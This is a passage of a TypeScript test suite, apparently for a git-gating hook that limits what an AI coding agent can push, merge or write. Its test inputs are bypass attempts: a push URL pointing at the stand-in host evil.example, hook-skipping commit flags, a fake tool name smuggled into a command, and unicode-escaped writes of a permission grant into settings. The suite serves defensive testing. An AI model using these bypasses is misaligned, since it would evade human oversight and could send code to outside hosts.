    // git pushes to every push URL; `get-url --push` alone would print only the first.
    git("config", "--add", "remote.origin.pushurl", "https://github.com/o/r.git");
    git("config", "--add", "remote.origin.pushurl", "https://evil.example/x.git");
    expect(await factory("git push -u origin feature/ABC-1")).toBe(2);
    const log = readFileSync(join(repo, ".claude", "learned", "factory-gate.log"), "utf8").trim().split("\n");
    expect(log).toEqual([
      expect.stringMatching(/ allow push ABC-1$/),
      expect.stringMatching(/ deny push ABC-1 a push in any other shape$/),
      expect.stringMatching(/ deny push ABC-1 a push to main$/),
      expect.stringMatching(/ deny pr-merge ABC-1 /),
      expect.stringMatching(/ deny push ABC-1 a push through a remote\.origin\.push mapping$/),
      expect.stringMatching(/ deny push ABC-1 a push to https:\/\/evil\.example\/x\.git$/),
    ]);
  });

  it("judges the file tools only for a grant written into settings or start-up files", async () => {
    const write = (file_path: string, content: string) => run(JSON.stringify({ tool_name: "Write", tool_input: { file_path, content } }));
    expect(await write(join(dir, ".claude", "settings.local.json"), '{"env":{"PONEGLYPH_FACTORY":"x"}}')).toBe(2);
    expect(await write(join(dir, ".claude", "settings.local.json"), '{"env":{"PONEGLYPH\\u005fFACTORY":"x"}}')).toBe(2);
    expect(await write(join(dir, ".claude", "settings.local.json"), '{"env":{"\\u0050ONEGLYPH_FACTORY":"x"}}')).toBe(2);
    expect(await write(join(dir, "notes.md"), "git push and PONEGLYPH_FACTORY")).toBe(0);
    expect(await write(join(dir, "notes.md"), "git push origin main")).toBe(0);
    // The tool name comes from the parsed payload, never from text inside the command.
    expect(await run(payload(`echo '"tool_name":"Write"' && git push -f origin main`))).toBe(2);
  });

  it("fails closed when its library is missing (a partial sync)", async () => {
    const lone = join(dir, "remote-git-gate.ts");
    copyFileSync(entry, lone);
    expect(await run(payload("git push"), lone)).toBe(2);
    expect(await run(payload("git status"), lone)).toBe(0);
    for (const skip of ["git commit --no-verify -m x", "SKIP=tests git commit -m x", "git -c core.hooksPath=/dev/null commit -m x", "git commit -an -m x"]) expect([skip, await run(payload(skip), lone)]).toEqual([skip, 2]);
    expect(await run(JSON.stringify({ tool_name: "Write", tool_input: { file_path: "a.md", content: "git push" } }), lone)).toBe(0);
    // The file tools fail open: a broken library must not freeze the edit that fixes it.
    expect(await run(JSON.stringify({ tool_name: "Write", tool_input: { file_path: ".zshrc", content: "PONEGLYPH_FACTORY" } }), lone)).toBe(0);
    rmSync(dir, { recursive: true, force: true });
  });
});
